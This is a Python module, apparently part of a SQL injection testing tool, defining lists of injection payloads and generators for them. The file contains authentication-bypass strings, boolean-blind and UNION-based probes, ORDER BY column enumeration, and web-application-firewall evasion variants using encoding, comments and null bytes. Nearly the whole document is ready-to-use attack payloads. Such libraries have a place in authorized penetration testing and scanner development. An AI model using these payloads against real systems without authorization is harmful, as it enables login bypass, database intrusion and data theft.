"""Generic/universal SQL injection payloads."""

from typing import List, Dict


class GenericPayloads:
    """Universal SQL injection payloads that work across DBMS."""

    # Basic boundary testing
    BOUNDARY_TESTS = [
        "'",
        "''",
        '"',
        '`',
        "\\",
        "')",
        "'))",
        "';",
        '";',
    ]

    # Authentication bypass payloads
    AUTH_BYPASS = [
        "' OR '1'='1",
        "' OR '1'='1'-- -",
        "' OR '1'='1'/*",
        "' OR 1=1-- -",
        "' OR 1=1#",
        '" OR "1"="1',
        '" OR "1"="1"-- -',
        "' OR 'x'='x",
        "' OR 'a'='a",
        "admin'-- -",
        "admin'#",
        "admin'/*",
        "') OR ('1'='1",
        "') OR ('1'='1'-- -",
        "')) OR (('1'='1",
        "' OR 1=1 LIMIT 1-- -",
        "' OR 'x'='x' LIMIT 1-- -",
        "1' OR '1'='1",
        "1') OR ('1'='1",
        "' OR ''='",
        "' OR 1-- -",
        "' OR 1#",
        "or 1=1",
        "or 1=1-- -",
        "' or ''-'",
        "' or '' '",
        "' or ''&'",
        "' or ''^'",
        "' or ''*'",
        "or 1=1#",
        "or 1=1/*",
        "admin' or '1'='1",
        "admin' or '1'='1'-- -",
        "admin' or '1'='1'#",
        "admin' or '1'='1'/*",
        "admin') or ('1'='1",
        "admin') or ('1'='1'-- -",
    ]

    # Boolean-based blind payloads
    BOOLEAN_TRUE = [
        "' AND '1'='1",
        "' AND 1=1-- -",
        "' AND 'a'='a",
        '" AND "1"="1',
        " AND 1=1",
        "') AND ('1'='1",
        "')) AND (('1'='1",
    ]

    BOOLEAN_FALSE = [
        "' AND '1'='2",
        "' AND 1=2-- -",
        "' AND 'a'='b",
        '" AND "1"="2',
        " AND 1=2",
        "') AND ('1'='2",
        "')) AND (('1'='2",
    ]

    # Comment sequences
    COMMENTS = [
        "-- -",
        "--",
        "#",
        "/**/",
        "/*",
        "-- ",
        ";--",
        ";#",
    ]

    # NULL value variations
    NULL_VALUES = [
        "NULL",
        "null",
        "Null",
        "'NULL'",
        "''",
        '""',
    ]

    # Numeric injection payloads
    NUMERIC = [
        "1 OR 1=1",
        "1 AND 1=1",
        "1 AND 1=2",
        "-1 OR 1=1",
        "-1' OR 1=1-- -",
        "1' AND '1'='1",
        "1' AND '1'='2",
        "1 ORDER BY 1",
        "1 ORDER BY 10",
        "1 ORDER BY 100",
    ]

    # UNION-based probe payloads
    UNION_PROBES = [
        "' UNION SELECT NULL-- -",
        "' UNION SELECT NULL,NULL-- -",
        "' UNION SELECT NULL,NULL,NULL-- -",
        "' UNION SELECT NULL,NULL,NULL,NULL-- -",
        "' UNION SELECT NULL,NULL,NULL,NULL,NULL-- -",
        '" UNION SELECT NULL-- -',
        ") UNION SELECT NULL-- -",
        "') UNION SELECT NULL-- -",
    ]

    # String concatenation (universal)
    CONCAT_TESTS = [
        "' + '",
        "' || '",
        "' ' '",
        "concat('a','b')",
    ]

    # WAF bypass techniques
    WAF_BYPASS = [
        # Case variation
        "' oR '1'='1",
        "' Or '1'='1",
        "' OR '1'='1",
        "' aNd '1'='1",
        "' AnD '1'='1",

        # Comment injection
        "'/**/OR/**/1=1-- -",
        "'/**/AND/**/1=1-- -",
        "' /*!OR*/ 1=1-- -",
        "' /*!50000OR*/ 1=1-- -",

        # Whitespace substitution
        "'\tOR\t1=1-- -",
        "'\nOR\n1=1-- -",
        "'\rOR\r1=1-- -",
        "'%09OR%091=1-- -",
        "'%0aOR%0a1=1-- -",
        "'%0dOR%0d1=1-- -",

        # URL encoding
        "%27%20OR%201=1-- -",
        "%27%20AND%201=1-- -",

        # Double URL encoding
        "%2527%2520OR%25201=1-- -",

        # Null byte injection
        "%00' OR 1=1-- -",
        "'\x00 OR 1=1-- -",

        # Keyword splitting
        "' O/**/R 1=1-- -",
        "' A/**/ND 1=1-- -",
        "' UN/**/ION SE/**/LECT-- -",

        # Alternative operators
        "' || 1=1-- -",
        "' && 1=1-- -",
    ]

    @classmethod
    def get_all_payloads(cls) -> List[str]:
        """Get all generic payloads."""
        payloads = []
        payloads.extend(cls.BOUNDARY_TESTS)
        payloads.extend(cls.AUTH_BYPASS)
        payloads.extend(cls.BOOLEAN_TRUE)
        payloads.extend(cls.NUMERIC)
        payloads.extend(cls.UNION_PROBES)
        payloads.extend(cls.WAF_BYPASS)
        return list(set(payloads))

    @classmethod
    def get_by_category(cls, category: str) -> List[str]:
        """Get payloads by category."""
        categories = {
            'boundary': cls.BOUNDARY_TESTS,
            'auth': cls.AUTH_BYPASS,
            'boolean': cls.BOOLEAN_TRUE + cls.BOOLEAN_FALSE,
            'numeric': cls.NUMERIC,
            'union': cls.UNION_PROBES,
            'waf': cls.WAF_BYPASS,
        }
        return categories.get(category.lower(), [])

    @classmethod
    def get_boolean_pairs(cls) -> List[Dict[str, str]]:
        """Get boolean true/false payload pairs."""
        pairs = []
        for t, f in zip(cls.BOOLEAN_TRUE, cls.BOOLEAN_FALSE):
            pairs.append({'true': t, 'false': f})
        return pairs

    @classmethod
    def generate_order_by(cls, max_columns: int = 50) -> List[str]:
        """Generate ORDER BY payloads for column detection."""
        payloads = []
        for i in range(1, max_columns + 1):
            payloads.extend([
                f"' ORDER BY {i}-- -",
                f'" ORDER BY {i}-- -',
                f") ORDER BY {i}-- -",
                f"') ORDER BY {i}-- -",
            ])
        return payloads

    @classmethod
    def generate_union(cls, min_cols: int = 1, max_cols: int = 20) -> List[str]:
        """Generate UNION SELECT payloads with varying column counts."""
        payloads = []
        for i in range(min_cols, max_cols + 1):
            nulls = ','.join(['NULL'] * i)
            payloads.extend([
                f"' UNION SELECT {nulls}-- -",
                f'" UNION SELECT {nulls}-- -',
                f") UNION SELECT {nulls}-- -",
                f"') UNION SELECT {nulls}-- -",
            ])
        return payloads
